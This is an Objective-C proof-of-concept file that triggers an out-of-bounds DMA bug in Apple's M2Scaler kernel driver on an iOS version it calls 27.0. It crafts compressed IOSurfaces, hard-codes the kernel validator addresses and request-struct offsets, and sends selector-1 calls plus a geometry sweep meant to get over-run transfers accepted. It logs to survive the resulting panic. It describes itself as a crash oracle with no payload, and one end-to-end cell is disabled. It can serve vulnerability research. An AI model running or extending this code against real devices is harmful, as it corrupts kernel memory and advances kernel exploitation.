// poc_m2s_dev.m
//
// Device-side L4 closer for the AppleM2ScalerCSCDriver compressed-plane
// extent bug (27.0/27.2 inverted check, fixed 27.3).
//
// What this run does, in order (each cell logged + fsynced first):
//   A. create compressed surfaces through CoreVideo ('&BGA' etc), dump the
//      plane dict as iOS read it back;
//   B. SAFE reject cell: destination = a TALL compressed plane. The validator's
//      own stride check (`min_stride = rows * stride > stride`) fires before
//      any DMA, returns kIOReturnBadMedia and (when the kext debug flag is on)
//      logs "Stride %llu is less than expected minimum stride %llu" with the
//      ACTUAL stride = D+0x18 -- the value this campaign could not locate
//      statically;
//   C. ONE end-to-end cell with a natural type-3/af-5 pair (distinct objects).
//      On 27.0 this is the accepted over-run arm; if it reaches the DMA it can
//      panic. It is fired last, once, and every prior step is receipted.
//
// Crash oracle only: no payload, no kread/kwrite, no leak.

#import <Foundation/Foundation.h>
#import <IOKit/IOKitLib.h>
#import <mach/mach.h>
#import <signal.h>
#import <stdarg.h>
#import <stdint.h>
#import <stdio.h>
#import <string.h>
#import <errno.h>
#import <unistd.h>
#import <fcntl.h>
#import <dlfcn.h>

#define M2S_SEL_TRANSFORM      1
#define M2S_STRUCT_SIZE        0x1b0u
#define M2S_SCALAR_OUT_COUNT   3u

#define M2S_OFF_SRC_ID         0x00u
#define M2S_OFF_DST_ID         0x04u
#define M2S_OFF_FLAGS2         0x08u
#define M2S_OFF_AUX            0x18u
#define M2S_OFF_FLAGS          0x20u
#define M2S_OFF_MODE           0x2cu
#define M2S_OFF_SRC_W          0x48u
#define M2S_OFF_SRC_H          0x4cu
#define M2S_OFF_DIM_SRC_W      0x60u
#define M2S_OFF_DIM_SRC_H      0x64u
#define M2S_OFF_DIM_DST_W      0x68u
#define M2S_OFF_DIM_DST_H      0x6cu
#define M2S_OFF_DST_W          0x70u
#define M2S_OFF_DST_H          0x74u
#define M2S_OFF_PLANE_ADDR_FMT 0x8cu

#define M2S_FLAG_NO_OPTIONS    0x2000ull

// ---------------------------------------------------------------------------
// Logging: every line fsynced so the last one survives a panic.
// ---------------------------------------------------------------------------
static int gFD = -1;

static void logOpen(void) {
    NSArray<NSString *> *docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory,
                                                                   NSUserDomainMask, YES);
    if (docs.count == 0) return;
    NSString *p = [docs.firstObject stringByAppendingPathComponent:@"kread_m2s_dev.log"];
    gFD = open(p.fileSystemRepresentation, O_WRONLY | O_CREAT | O_TRUNC, 0644);
    printf("M2S log: %s fd=%d\n", p.fileSystemRepresentation, gFD);
}

static void LOG(NSString *fmt, ...) {
    va_list ap; va_start(ap, fmt);
    NSString *s = [[NSString alloc] initWithFormat:fmt arguments:ap];
    va_end(ap);
    printf("%s\n", s.UTF8String);
    if (gFD < 0) return;
    NSData *d = [[s stringByAppendingString:@"\n"] dataUsingEncoding:NSUTF8StringEncoding];
    const uint8_t *b = d.bytes; size_t left = d.length;
    while (left > 0) { ssize_t n = write(gFD, b, left); if (n <= 0) break; b += n; left -= (size_t)n; }
    fsync(gFD);
}

static const char *kr_name(kern_return_t kr) {
    switch (kr) {
        case KERN_SUCCESS:          return "kIOReturnSuccess";
        case kIOReturnBadArgument:  return "kIOReturnBadArgument(0xe00002c2)";
        case kIOReturnUnsupported:  return "kIOReturnUnsupported(0xe00002c7)";
        case kIOReturnNotFound:     return "kIOReturnNotFound(0xe00002f0)";
        case kIOReturnNotPermitted: return "kIOReturnNotPermitted";
        case kIOReturnNoDevice:     return "kIOReturnNoDevice";
        case kIOReturnExclusiveAccess: return "kIOReturnExclusiveAccess";
        case 0xe00002d1:            return "kIOReturnBadMedia(0xe00002d1=validator)";
        default:                    return "other";
    }
}

static void onSignal(int sig) {
    LOG(@"M2S! SIGNAL %d (%s) -- crash oracle hit, re-raising", sig, strsignal(sig));
    signal(sig, SIG_DFL); raise(sig);
}

// ---------------------------------------------------------------------------
// Private ABI (dlsym'd; the iOS SDK ships no IOSurface headers)
// ---------------------------------------------------------------------------
typedef struct __IOSurface *IOSurfaceRef;
typedef void *CVPixelBufferRef;

typedef IOSurfaceRef (*ios_create_t)(CFDictionaryRef);
typedef uint32_t     (*ios_get_id_t)(IOSurfaceRef);
typedef size_t       (*ios_get_w_t)(IOSurfaceRef);
typedef size_t       (*ios_get_h_t)(IOSurfaceRef);
typedef size_t       (*ios_get_bpr_t)(IOSurfaceRef);
typedef size_t       (*ios_get_alloc_t)(IOSurfaceRef);
typedef size_t       (*ios_get_planes_t)(IOSurfaceRef);
typedef size_t       (*ios_get_plane_size_t)(IOSurfaceRef, size_t);
typedef size_t       (*ios_get_plane_off_t)(IOSurfaceRef, size_t);
typedef uint32_t     (*ios_plane_u32_t)(IOSurfaceRef, size_t);
typedef bool         (*ios_needs_bind_t)(IOSurfaceRef);
typedef kern_return_t (*ios_bind_accel_t)(IOSurfaceRef, uint32_t, uint32_t);
typedef CFTypeRef    (*ios_copy_value_t)(IOSurfaceRef, CFStringRef);
typedef CFDictionaryRef (*ios_copy_all_t)(IOSurfaceRef);

typedef int32_t (*cv_create_t)(CFAllocatorRef, size_t, size_t, uint32_t,
                               CFDictionaryRef, CVPixelBufferRef *);
typedef IOSurfaceRef (*cv_get_ios_t)(CVPixelBufferRef);
typedef void (*cv_release_t)(CVPixelBufferRef);

static ios_create_t      ios_create;
static ios_get_id_t      ios_get_id;
static ios_get_w_t       ios_get_w;
static ios_get_h_t       ios_get_h;
static ios_get_bpr_t     ios_get_bpr;
static ios_get_alloc_t   ios_get_alloc;
static ios_get_planes_t  ios_get_planes;
static ios_get_plane_size_t ios_get_plane_size;
static ios_get_plane_off_t  ios_get_plane_off;
static ios_plane_u32_t   ios_get_comp_type;
static ios_plane_u32_t   ios_get_addr_fmt;
static ios_plane_u32_t   ios_get_wict;
static ios_plane_u32_t   ios_get_hict;
static ios_plane_u32_t   ios_get_ctw;
static ios_plane_u32_t   ios_get_cth;
static ios_plane_u32_t   ios_get_bptd;
static ios_plane_u32_t   ios_get_bprtd;
static ios_plane_u32_t   ios_get_bprh;
static ios_plane_u32_t   ios_get_bpcth;
static ios_plane_u32_t   ios_get_footprint;
static ios_needs_bind_t  ios_needs_bind;
static ios_bind_accel_t  ios_bind_accel;
static ios_copy_value_t  ios_copy_value;
static ios_copy_all_t    ios_copy_all;

static cv_create_t       cv_create;
static cv_get_ios_t      cv_get_ios;
static cv_release_t      cv_release;

// ---------------------------------------------------------------------------
// Dictionary helpers
// ---------------------------------------------------------------------------
static void set_num(CFMutableDictionaryRef d, CFStringRef k, int64_t v) {
    CFNumberRef n = CFNumberCreate(kCFAllocatorDefault, kCFNumberSInt64Type, &v);
    CFDictionarySetValue(d, k, n);
    CFRelease(n);
}
static CFMutableDictionaryRef new_dict(void) {
    return CFDictionaryCreateMutable(kCFAllocatorDefault, 0,
        &kCFTypeDictionaryKeyCallBacks, &kCFTypeDictionaryValueCallBacks);
}
static CFStringRef K(CFStringRef s) { return s; }

// ---------------------------------------------------------------------------
// Plane dump
// ---------------------------------------------------------------------------
static void describe(NSString *tag, IOSurfaceRef s) {
    if (!s) { LOG(@"M2S %@ surface=NULL", tag); return; }
    size_t n = ios_get_planes ? ios_get_planes(s) : 0;
    LOG(@"M2S %@ id=%u %zux%zu bpr=%zu alloc=0x%zx planes=%zu", tag,
        ios_get_id ? ios_get_id(s) : 0,
        ios_get_w ? ios_get_w(s) : 0, ios_get_h ? ios_get_h(s) : 0,
        ios_get_bpr ? ios_get_bpr(s) : 0,
        ios_get_alloc ? ios_get_alloc(s) : 0, n);
    for (size_t i = 0; i < n && i < 4; i++) {
        LOG(@"M2S %@ plane[%zu] off=0x%zx size=0x%zx ct=%u af=%u tile=%ux%u tiles=%ux%u bptd=%u bprtd=%u bprHdr=%u bpcth=%u foot=%u",
            tag, i,
            ios_get_plane_off ? ios_get_plane_off(s, i) : 0,
            ios_get_plane_size ? ios_get_plane_size(s, i) : 0,
            ios_get_comp_type ? ios_get_comp_type(s, i) : 0xffffffffu,
            ios_get_addr_fmt ? ios_get_addr_fmt(s, i) : 0xffffffffu,
            ios_get_ctw ? ios_get_ctw(s, i) : 0xffffffffu,
            ios_get_cth ? ios_get_cth(s, i) : 0xffffffffu,
            ios_get_wict ? ios_get_wict(s, i) : 0xffffffffu,
            ios_get_hict ? ios_get_hict(s, i) : 0xffffffffu,
            ios_get_bptd ? ios_get_bptd(s, i) : 0xffffffffu,
            ios_get_bprtd ? ios_get_bprtd(s, i) : 0xffffffffu,
            ios_get_bprh ? ios_get_bprh(s, i) : 0xffffffffu,
            ios_get_bpcth ? ios_get_bpcth(s, i) : 0xffffffffu,
            ios_get_footprint ? ios_get_footprint(s, i) : 0xffffffffu);
    }
    if (ios_copy_all) {
        CFDictionaryRef all = ios_copy_all(s);
        LOG(@"M2S %@ allValues=%@", tag, all ? (__bridge id)all : @"NULL");
        if (all) CFRelease(all);
    }
}

// ---------------------------------------------------------------------------
// CoreVideo surface creation (the known-good type-3/af-5 producer)
// ---------------------------------------------------------------------------
static IOSurfaceRef cv_make(NSString *tag, uint32_t fmt, uint32_t w, uint32_t h) {
    if (!cv_create || !cv_get_ios) { LOG(@"M2S CV %@ unavailable", tag); return NULL; }
    CFMutableDictionaryRef attrs = new_dict();
    CFMutableDictionaryRef sattrs = new_dict();   // IOSurfaceProperties (empty)
    CFDictionarySetValue(attrs, CFSTR("IOSurfaceProperties"), sattrs);
    CFRelease(sattrs);
    CVPixelBufferRef pb = NULL;
    int32_t rc = cv_create(kCFAllocatorDefault, w, h, fmt, attrs, &pb);
    CFRelease(attrs);
    LOG(@"M2S CV %@ fmt=0x%08x %ux%u create rc=0x%08x pb=%p", tag, fmt, w, h, rc, (void *)pb);
    if (rc != 0 || !pb) return NULL;
    IOSurfaceRef s = cv_get_ios(pb);
    LOG(@"M2S CV %@ -> IOSurface %p (CVPixelBuffer kept alive for the run)", tag, (void *)s);
    return s;   // pixel buffer intentionally not released (surface must stay alive)
}

// Exact replica of the macOS '&BGA' 64x16 baseline CreationProperties, with a
// parameterised height. Used when CoreVideo refuses the compressed format.
static IOSurfaceRef manual_make_ex(NSString *tag, uint32_t w, uint32_t h, uint32_t bptd) {
    if (!ios_create) return NULL;
    uint64_t tileW = 16, tileH = 16;
    uint64_t tilesX = (w + tileW - 1) / tileW;
    uint64_t tilesY = (h + tileH - 1) / tileH;
    uint64_t bprtd = tilesX * bptd;
    uint64_t bprh = tilesX * 8;
    uint64_t dataRegion = tilesY * bprtd;
    uint64_t hdrRegion = ((tilesY * bprh) + 127) & ~127ull;
    uint64_t planeSize = dataRegion + hdrRegion;
    uint64_t alloc = planeSize + 64;

    CFMutableDictionaryRef p = new_dict();
    set_num(p, CFSTR("IOSurfaceAllocSize"), (int64_t)alloc);
    set_num(p, CFSTR("IOSurfaceElementHeight"), 1);
    set_num(p, CFSTR("IOSurfaceElementWidth"), 1);
    set_num(p, CFSTR("IOSurfaceHeight"), h);
    set_num(p, CFSTR("IOSurfacePixelFormat"), 'BGRA');
    set_num(p, CFSTR("IOSurfacePixelSizeCastingAllowed"), 1);
    set_num(p, CFSTR("IOSurfaceSubsampling"), 1);
    set_num(p, CFSTR("IOSurfaceWidth"), w);

    CFMutableDictionaryRef pl = new_dict();
    set_num(pl, CFSTR("IOSurfaceAddressFormat"), 5);
    set_num(pl, CFSTR("IOSurfacePlaneBase"), 0);
    set_num(pl, CFSTR("IOSurfacePlaneBitsPerElement"), 32);
    set_num(pl, CFSTR("IOSurfacePlaneBytesPerCompressedTileHeader"), 8);
    set_num(pl, CFSTR("IOSurfacePlaneBytesPerElement"), bptd);
    set_num(pl, CFSTR("IOSurfacePlaneBytesPerRowOfCompressedTileHeaderGroups"), bprh);
    set_num(pl, CFSTR("IOSurfacePlaneBytesPerTileData"), bptd);
    set_num(pl, CFSTR("IOSurfacePlaneCompressedTileDataRegionOffset"), 0);
    set_num(pl, CFSTR("IOSurfacePlaneCompressedTileHeaderRegionOffset"), dataRegion);
    set_num(pl, CFSTR("IOSurfacePlaneCompressedTileHeight"), tileH);
    set_num(pl, CFSTR("IOSurfacePlaneCompressedTileWidth"), tileW);
    set_num(pl, CFSTR("IOSurfacePlaneCompressionType"), 3);
    set_num(pl, CFSTR("IOSurfacePlaneElementHeight"), tileH);
    set_num(pl, CFSTR("IOSurfacePlaneElementWidth"), tileW);
    set_num(pl, CFSTR("IOSurfacePlaneHeight"), h);
    set_num(pl, CFSTR("IOSurfacePlaneHeightInCompressedTiles"), tilesY);
    set_num(pl, CFSTR("IOSurfacePlaneHorizontalPixelOffsetWithinCompressedTileArray"), 0);
    set_num(pl, CFSTR("IOSurfacePlaneOffset"), 0);
    set_num(pl, CFSTR("IOSurfacePlaneSize"), planeSize);
    set_num(pl, CFSTR("IOSurfacePlaneVerticalPixelOffsetWithinCompressedTileArray"), 0);
    set_num(pl, CFSTR("IOSurfacePlaneWidth"), w);
    set_num(pl, CFSTR("IOSurfacePlaneWidthInCompressedTiles"), tilesX);
    const void *one = pl;
    CFArrayRef arr = CFArrayCreate(kCFAllocatorDefault, &one, 1, &kCFTypeArrayCallBacks);
    CFDictionarySetValue(p, CFSTR("IOSurfacePlaneInfo"), arr);
    CFRelease(arr); CFRelease(pl);

    errno = 0;
    IOSurfaceRef s = ios_create(p);
    LOG(@"M2S manual %@ w=%u h=%u bptd=%u pitch=%llu planeSize=0x%llx -> %s errno=%d",
        tag, w, h, bptd, (unsigned long long)bprtd, (unsigned long long)planeSize,
        s ? "OK" : "NULL", errno);
    CFRelease(p);
    return s;
}

static IOSurfaceRef manual_make(NSString *tag, uint32_t w, uint32_t h) {
    return manual_make_ex(tag, w, h, 1024);
}

static IOSurfaceRef make_surface(NSString *tag, uint32_t fmt, uint32_t w, uint32_t h) {
    IOSurfaceRef s = cv_make(tag, fmt, w, h);
    if (!s) s = manual_make(tag, w, h);
    describe(tag, s);
    return s;
}

// ---------------------------------------------------------------------------
// Accelerator
// ---------------------------------------------------------------------------
typedef struct __IOSurfaceAccelerator *IOSurfaceAcceleratorRef;
typedef uint64_t (*ia_create_t)(CFAllocatorRef, CFDictionaryRef, IOSurfaceAcceleratorRef *);
typedef uint64_t (*ia_getsvc_t)(IOSurfaceAcceleratorRef, uint32_t *, uint32_t *);
// Exported private framework entry points (same ones the Mac harness drove):
//   TransferSurface(accel, src, dst, options, a4, a5, a6) -> _convertToTransform(mode=1)
//   TransformSurface(accel, src, dst, options, a4, a5)    -> prepare(mode=0) + sel1
typedef int32_t (*ia_transfer_t)(IOSurfaceAcceleratorRef, IOSurfaceRef, IOSurfaceRef,
                                 CFDictionaryRef, uintptr_t, uintptr_t, uintptr_t);
typedef int32_t (*ia_transform_t)(IOSurfaceAcceleratorRef, IOSurfaceRef, IOSurfaceRef,
                                  CFDictionaryRef, void *, void *);

static IOSurfaceAcceleratorRef gAcc;
static ia_create_t ia_create;
static ia_getsvc_t ia_getsvc;
static ia_transfer_t ia_transfer;
static ia_transform_t ia_transform;

static io_connect_t open_accel(uint32_t *outService) {
    void *h = dlopen("/System/Library/PrivateFrameworks/IOSurfaceAccelerator.framework/IOSurfaceAccelerator",
                     RTLD_NOW | RTLD_LOCAL);
    if (!h) h = RTLD_DEFAULT;
    ia_create = (ia_create_t)dlsym(h, "IOSurfaceAcceleratorCreate");
    ia_getsvc = (ia_getsvc_t)dlsym(h, "IOSurfaceAcceleratorGetServiceObject");
    ia_transfer = (ia_transfer_t)dlsym(h, "IOSurfaceAcceleratorTransferSurface");
    ia_transform = (ia_transform_t)dlsym(h, "IOSurfaceAcceleratorTransformSurface");
    LOG(@"M2S accel transfer=%p transform=%p", (void *)ia_transfer, (void *)ia_transform);
    if (!ia_create) { LOG(@"M2S accel: IOSurfaceAcceleratorCreate unresolved"); return 0; }
    gAcc = NULL;
    uint64_t rc = ia_create(kCFAllocatorDefault, NULL, &gAcc);
    LOG(@"M2S accel create rc=0x%08llx acc=%p", (unsigned long long)rc, (void *)gAcc);
    if (!gAcc) return 0;
    uint32_t svc = 0, conn = 0;
    if (ia_getsvc) {
        uint64_t g = ia_getsvc(gAcc, &svc, &conn);
        LOG(@"M2S accel GetServiceObject rc=0x%08llx service=0x%x conn=0x%x",
            (unsigned long long)g, svc, conn);
    }
    if (outService) *outService = svc;
    return conn;
}

static void bind_surface(IOSurfaceRef s) {
    if (!s) return;
    uint32_t sid = ios_get_id ? ios_get_id(s) : 0;
    bool needs = ios_needs_bind ? ios_needs_bind(s) : false;
    LOG(@"M2S bind id=%u needsBindAccel=%d", sid, (int)needs);
    if (needs && ios_bind_accel) {
        kern_return_t kr = ios_bind_accel(s, 0, 0);
        LOG(@"M2S bind id=%u rc=0x%08x (%s)", sid, kr, kr_name(kr));
    }
}

// ---------------------------------------------------------------------------
// sel1 request
// ---------------------------------------------------------------------------
static void put32(uint8_t *b, size_t off, uint32_t v) { memcpy(b + off, &v, 4); }
static void put64(uint8_t *b, size_t off, uint64_t v) { memcpy(b + off, &v, 8); }

static kern_return_t transform(io_connect_t conn, const char *cell,
                               IOSurfaceRef src, IOSurfaceRef dst, int side) {
    uint8_t req[M2S_STRUCT_SIZE];
    memset(req, 0, sizeof(req));
    put32(req, M2S_OFF_SRC_ID, ios_get_id ? ios_get_id(src) : 0);
    put32(req, M2S_OFF_DST_ID, ios_get_id ? ios_get_id(dst) : 0);
    put64(req, M2S_OFF_FLAGS2, 0);
    put64(req, M2S_OFF_AUX, 0);
    put64(req, M2S_OFF_FLAGS, M2S_FLAG_NO_OPTIONS);
    put32(req, M2S_OFF_MODE, 0);
    put32(req, M2S_OFF_SRC_W, (uint32_t)(ios_get_w ? ios_get_w(src) : 0));
    put32(req, M2S_OFF_SRC_H, (uint32_t)(ios_get_h ? ios_get_h(src) : 0));
    put32(req, M2S_OFF_DST_W, (uint32_t)(ios_get_w ? ios_get_w(dst) : 0));
    put32(req, M2S_OFF_DST_H, (uint32_t)(ios_get_h ? ios_get_h(dst) : 0));
    put32(req, M2S_OFF_DIM_SRC_W, (uint32_t)(ios_get_w ? ios_get_w(src) : 0));
    put32(req, M2S_OFF_DIM_SRC_H, (uint32_t)(ios_get_h ? ios_get_h(src) : 0));
    put32(req, M2S_OFF_DIM_DST_W, (uint32_t)(ios_get_w ? ios_get_w(dst) : 0));
    put32(req, M2S_OFF_DIM_DST_H, (uint32_t)(ios_get_h ? ios_get_h(dst) : 0));
    put32(req, M2S_OFF_PLANE_ADDR_FMT + 0, 5);
    put32(req, M2S_OFF_PLANE_ADDR_FMT + 4, 5);

    uint64_t scalIn[1] = { (uint64_t)side };
    uint64_t scalOut[M2S_SCALAR_OUT_COUNT] = { 0, 0, 0 };
    uint32_t scalOutCnt = M2S_SCALAR_OUT_COUNT;
    LOG(@"M2S-CALL %s sel=1 structIn=0x1b0 scalarIn=1(side=%d) scalarOut=3 srcID=%u dstID=%u af=5",
        cell, side, ios_get_id ? ios_get_id(src) : 0, ios_get_id ? ios_get_id(dst) : 0);
    kern_return_t kr = IOConnectCallMethod(conn, M2S_SEL_TRANSFORM,
                                          scalIn, 1,
                                          req, M2S_STRUCT_SIZE,
                                          scalOut, &scalOutCnt,
                                          NULL, NULL);
    LOG(@"M2S %s rc=0x%08x (%s) scalOut=%llu/%llu/%llu cnt=%u", cell, kr, kr_name(kr),
        (unsigned long long)scalOut[0], (unsigned long long)scalOut[1],
        (unsigned long long)scalOut[2], scalOutCnt);
    return kr;
}

// ---------------------------------------------------------------------------
int main(void) {
    @autoreleasepool {
        logOpen();
        signal(SIGSEGV, onSignal); signal(SIGBUS, onSignal);
        signal(SIGILL, onSignal);  signal(SIGABRT, onSignal);

        LOG(@"M2S-BEGIN device L4 closer (27.0 RC; validator 0xfffffff009090ec8 b.lo@0xfffffff009091264)");
        LOG(@"M2S-CHECK 27.0 inverted: reject iff extent < size; 27.3 fixed b.hi@0xfffffff00910205c");

        void *ios = dlopen("/System/Library/Frameworks/IOSurface.framework/IOSurface", RTLD_NOW | RTLD_LOCAL);
        if (!ios) ios = RTLD_DEFAULT;
        void *cv = dlopen("/System/Library/Frameworks/CoreVideo.framework/CoreVideo", RTLD_NOW | RTLD_LOCAL);
        if (!cv) cv = RTLD_DEFAULT;
#define SYM(h, v, n) do { (v) = (typeof(v))dlsym(h, n); if (!(v)) (v) = (typeof(v))dlsym(RTLD_DEFAULT, n); } while (0)
        SYM(ios, ios_create,        "IOSurfaceCreate");
        SYM(ios, ios_get_id,        "IOSurfaceGetID");
        SYM(ios, ios_get_w,         "IOSurfaceGetWidth");
        SYM(ios, ios_get_h,         "IOSurfaceGetHeight");
        SYM(ios, ios_get_bpr,       "IOSurfaceGetBytesPerRow");
        SYM(ios, ios_get_alloc,     "IOSurfaceGetAllocSize");
        SYM(ios, ios_get_planes,    "IOSurfaceGetPlaneCount");
        SYM(ios, ios_get_plane_size,"IOSurfaceGetPlaneSize");
        SYM(ios, ios_get_plane_off, "IOSurfaceGetPlaneOffset");
        SYM(ios, ios_get_comp_type, "IOSurfaceGetCompressionTypeOfPlane");
        SYM(ios, ios_get_addr_fmt,  "IOSurfaceGetAddressFormatOfPlane");
        SYM(ios, ios_get_wict,      "IOSurfaceGetWidthInCompressedTilesOfPlane");
        SYM(ios, ios_get_hict,      "IOSurfaceGetHeightInCompressedTilesOfPlane");
        SYM(ios, ios_get_ctw,       "IOSurfaceGetCompressedTileWidthOfPlane");
        SYM(ios, ios_get_cth,       "IOSurfaceGetCompressedTileHeightOfPlane");
        SYM(ios, ios_get_bptd,      "IOSurfaceGetBytesPerTileDataOfPlane");
        SYM(ios, ios_get_bprtd,     "IOSurfaceGetBytesPerRowOfTileDataOfPlane");
        SYM(ios, ios_get_bprh,      "IOSurfaceGetBytesPerRowOfCompressedTileHeaderGroupsOfPlane");
        SYM(ios, ios_get_bpcth,     "IOSurfaceGetBytesPerCompressedTileHeaderOfPlane");
        SYM(ios, ios_get_footprint, "IOSurfaceGetCompressionFootprintOfPlane");
        SYM(ios, ios_needs_bind,    "IOSurfaceNeedsBindAccel");
        SYM(ios, ios_bind_accel,    "IOSurfaceBindAccel");
        SYM(ios, ios_copy_value,    "IOSurfaceCopyValue");
        SYM(ios, ios_copy_all,      "IOSurfaceCopyAllValues");
        SYM(cv,  cv_create,         "CVPixelBufferCreate");
        SYM(cv,  cv_get_ios,        "CVPixelBufferGetIOSurface");
        SYM(cv,  cv_release,        "CVPixelBufferRelease");
#undef SYM

        uint32_t service = 0;
        io_connect_t conn = open_accel(&service);
        if (!conn) { LOG(@"M2S REFUSE no accelerator connection"); return 3; }

        // ---- A. compressed surfaces through CoreVideo -------------------
        IOSurfaceRef a1 = make_surface(@"cvA1", '&BGA', 64, 16);
        IOSurfaceRef a2 = make_surface(@"cvA2", '&BGA', 64, 16);
        if (!a1) a1 = make_surface(@"cvB1", '&8v0', 64, 16);
        if (!a2) a2 = make_surface(@"cvB2", '&8v0', 64, 16);
        // SAFE tall destination: forces the validator stride check.
        IOSurfaceRef tall = make_surface(@"cvTall", '&BGA', 64, 8192);
        if (!tall) tall = manual_make(@"manTall", 64, 8192);
        describe(@"manTall", tall);

        if (a1) bind_surface(a1);
        if (a2) bind_surface(a2);
        if (tall) bind_surface(tall);

        // ---- B. SAFE reject cells (no DMA: stride check fires first) ----
        if (a1 && tall) {
            LOG(@"M2S CELL B framework path, tall dst (safe): Transfer then Transform");
            if (ia_transfer) {
                int32_t r = ia_transfer(gAcc, a1, tall, NULL, 0, 0, 0);
                LOG(@"M2S B1-transfer-tall rc=0x%08x (%s)", (uint32_t)r, kr_name((kern_return_t)r));
            }
            if (ia_transform) {
                int32_t r = ia_transform(gAcc, a1, tall, NULL, NULL, NULL);
                LOG(@"M2S B2-transform-tall rc=0x%08x (%s)", (uint32_t)r, kr_name((kern_return_t)r));
            }
            LOG(@"M2S CELL B raw sel1 tall-dst");
            transform(conn, "B0-tall-dst-s0", a1, tall, 0);
        } else {
            LOG(@"M2S SKIP B (a1=%p tall=%p)", (void *)a1, (void *)tall);
        }

        // ---- C. ONE end-to-end cell: natural type-3/af-5 pair -----------
        // Already receipted in the previous run (C0-transfer-pair rc=0). Not
        // repeated here: every accepted cell is an over-run DMA.
        if (0 && a1 && a2 && a1 != a2) {
            LOG(@"M2S CELL C end-to-end compressed pair via framework TransferSurface, DISTINCT objects (over-run accepted on 27.0; may reach DMA)");
            if (ia_transfer) {
                int32_t r = ia_transfer(gAcc, a1, a2, NULL, 0, 0, 0);
                LOG(@"M2S C0-transfer-pair rc=0x%08x (%s)", (uint32_t)r, kr_name((kern_return_t)r));
            } else {
                LOG(@"M2S C0-transfer-pair unavailable; raw sel1 follows");
                transform(conn, "C0-pair-s0", a1, a2, 0);
            }
        } else {
            LOG(@"M2S SKIP C (a1=%p a2=%p)", (void *)a1, (void *)a2);
        }

        // ---- D. bptd / geometry sweep on manual type-3 planes -----------
        // On 27.0 accept iff extent >= planeSize, extent = rows*stride*MB.
        // With a reduced bptd the plane pitch (tilesX*bptd) shrinks while the
        // height stays large, so a reject (kIOReturnBadMedia 0xe00002d1) is
        // expected iff D+0x18 tracks the plane pitch. A reject also gives the
        // kext a chance to log the ACTUAL stride. Stops after 2 accepted cells.
        {
            struct { uint32_t w, h, bptd; const char *tag; } cells[] = {
                { 4096, 4096, 128, "E4-wide4k-tall4k-bptd128" }, // accept => stride*MB >= 2 MiB
                { 64,   8192, 128, "E2-tall-bptd128" },          // reject iff stride <= ~34k
            };
            int accepts = 0;
            for (unsigned i = 0; i < sizeof(cells)/sizeof(cells[0]) && accepts < 1; i++) {
                IOSurfaceRef s1 = manual_make_ex([NSString stringWithFormat:@"%s-src", cells[i].tag],
                                                 cells[i].w, cells[i].h, cells[i].bptd);
                IOSurfaceRef s2 = manual_make_ex([NSString stringWithFormat:@"%s-dst", cells[i].tag],
                                                 cells[i].w, cells[i].h, cells[i].bptd);
                if (!s1 || !s2) { LOG(@"M2S %s skip (s1=%p s2=%p)", cells[i].tag, (void *)s1, (void *)s2); continue; }
                bind_surface(s2);
                if (ia_transfer) {
                    int32_t r = ia_transfer(gAcc, s1, s2, NULL, 0, 0, 0);
                    LOG(@"M2S %s transfer rc=0x%08x (%s)", cells[i].tag, (uint32_t)r, kr_name((kern_return_t)r));
                    if (r == 0) accepts++;
                }
                CFRelease(s1); CFRelease(s2);
            }
            LOG(@"M2S E-sweep done accepts=%d (cap 1)", accepts);
        }

        LOG(@"M2S-END done; grep syslog for 'less than expected minimum stride' / 'ActualStride'");
        if (conn) IOServiceClose(conn);
        if (gAcc) CFRelease((CFTypeRef)gAcc);
    }
    return 0;
}
